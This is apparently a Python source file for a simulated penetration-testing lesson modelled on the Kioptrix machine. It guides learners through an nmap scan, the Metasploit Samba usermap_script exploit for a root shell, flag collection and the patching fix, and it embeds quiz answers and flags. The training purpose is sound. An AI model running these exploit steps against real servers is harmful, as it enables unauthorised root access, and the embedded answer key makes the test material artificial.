from ..sim.shell import Host
from ..sim.vfs import VFS
from .base import Q, Room, Task
from .common import add_attackbox


def build(m):
    add_attackbox(m)
    s = m.s
    fs = VFS()
    fs.put("/tmp", mode=0o1777)
    fs.put("/root", owner="root", mode=0o700)
    fs.put("/root/root.txt", s.flag("deepwater") + "\n", "root", mode=0o600)
    fs.put("/root/notes.txt", "TODO: this Samba is years out of date. Patch it before someone notices.\n", "root", mode=0o600)
    fs.put("/etc/hostname", "kioptrix\n")
    fs.put("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nharold:x:1001:1001::/home/harold:/bin/bash\n", mode=0o644)
    fs.put("/etc/samba/smb.conf", "[global]\n  workgroup = WORKGROUP\n  server string = Samba Server\n  security = share\n", "root")
    fs.put("/home/harold", owner="harold", mode=0o755)
    fs.put("/home/harold/user.txt", s.flag("first_mate") + "\n", "harold", mode=0o644)
    fs.put("/home/harold/.bash_history", "smbclient -L //localhost\nmysql -u root\nexit\n", "harold", mode=0o600)
    fs.put("/var/www/html/index.html", "<h1>Test Page for the Apache HTTP Server</h1>\n", "root")
    users = {"root": 0, "harold": 1001}
    m.hosts["kioptrix"] = Host("kioptrix", fs, {"root": ["root"], "harold": ["harold"]}, users, {**users},
                               {"root": "", "harold": "harold123"}, ip=m.ip, interfaces=[("eth0", m.ip)])
    ports = [(22, "ssh", "OpenSSH 2.9p2 (protocol 1.99)"), (80, "http", "Apache httpd 1.3.20 ((Unix))"),
             (139, "netbios-ssn", "Samba smbd 2.2.1a (workgroup: WORKGROUP)"), (443, "https", "Apache/mod_ssl 2.8.4")]
    m.targets[m.ip] = {"name": "kioptrix", "ping": True, "ttl": 64, "nix": m.hosts["kioptrix"], "vulns": {"samba"}, "os": "Linux 2.4.x",
                       "ports": [{"port": p, "service": n, "version": v} for p, n, v in ports],
                       "info": "Service Info: Host: KIOPTRIX; OS: Unix", "safe_scripts": "", "vuln_scripts": []}
    m.home_url = ""


ROOM = Room(
    id="kioptrix", title="Kioptrix", day="Day 10", level="Medium", minutes=75,
    summary="An old Linux server runs a Samba file service from another decade. Find it, exploit it with Metasploit, and land straight in a root shell.",
    learn=["Service-version scanning", "Exploiting a vulnerable Samba", "Finding flags on Linux", "Why old services are dangerous"], build=build,
    tasks=[
        Task("Scan the server", """
<p>The server is at <code>{IP}</code>. Scan it for service versions:</p>
<pre class=cmd>nmap -sV {IP}</pre>
<p>You will see a web server, SSH and a Windows-style file-sharing service called <b>Samba</b>, on port 139. Note the Samba version. It is very old, and old Samba has a famous flaw that lets an attacker run commands as root.</p>""", [
            Q("sambaport", "Which port is the Samba file service on?", answer=["139", "139/tcp"], shape="***", hint="Look for netbios-ssn or smbd in the scan."),
            Q("old", "Why is the version number such useful information to an attacker?", kind="choice", answer="It points to the exact known exploit that works against it",
              options=["It tells you the admin's name", "It points to the exact known exploit that works against it", "It is needed to ping the host"], hint="Old version plus known bug equals a ready-made exploit."),
        ]),
        Task("Exploit Samba", """
<p>Open Metasploit and find the Samba command-execution exploit:</p>
<pre class=cmd>msfconsole</pre>
<pre class=cmd>search usermap_script</pre>
<p>Select it, point it at the target, set your listening address and run it. This flaw runs your command as the Samba service, which here is root, so the shell you get is already root. There is no password to crack.</p>
<pre class=cmd>use exploit/multi/samba/usermap_script</pre>
<pre class=cmd>set RHOSTS {IP}</pre>
<pre class=cmd>set LHOST {ATTACK}</pre>
<pre class=cmd>run</pre>
<p>When the session opens, confirm who you are:</p>
<pre class=cmd>whoami</pre>
<pre class=cmd>id</pre>""", [
            Q("module", "What is the full path of the Samba exploit?", answer=["exploit/multi/samba/usermap_script", "multi/samba/usermap_script"], shape="exploit/multi/samba/***", points=15),
            Q("whoami", "After the exploit, run id. Which user are you?", answer="root", shape="****", points=20, hint="The Samba service runs as root, so you are root straight away."),
        ]),
        Task("Collect both flags", """
<p>You are root, so nothing on this machine is off-limits. There is a user flag in a home folder and a root flag in root's home. Move around with <code>cd</code> and <code>ls</code>, and read files with <code>cat</code>.</p>
<pre class=cmd>cat /home/harold/user.txt</pre>
<pre class=cmd>cat /root/root.txt</pre>""", [
            Q("userflag", "What is the user flag?", answer=lambda s: s.flag("first_mate"), shape="FLAG{...}", points=15),
            Q("rootflag", "What is the root flag?", answer=lambda s: s.flag("deepwater"), shape="FLAG{...}", points=20),
        ]),
        Task("Close it down", """
<p>One command gave you the entire machine, because the service was ancient. The fix is the same tired lesson every one of these boxes teaches.</p>""", [
            Q("fix", "What is the real fix?", kind="choice", answer="Update Samba to a supported version, and remove it if it is not needed",
              options=["Give root a longer password", "Update Samba to a supported version, and remove it if it is not needed", "Change the server's IP address", "Disable ping"], hint="The exploit did not use a password at all."),
            Q("surface", "Running SSH, web, and file sharing all on one exposed box is an example of too much of what?", answer=["attack surface", "exposure", "surface"], shape="****** *******", hint="The more services you expose, the more ways in."),
        ]),
    ])
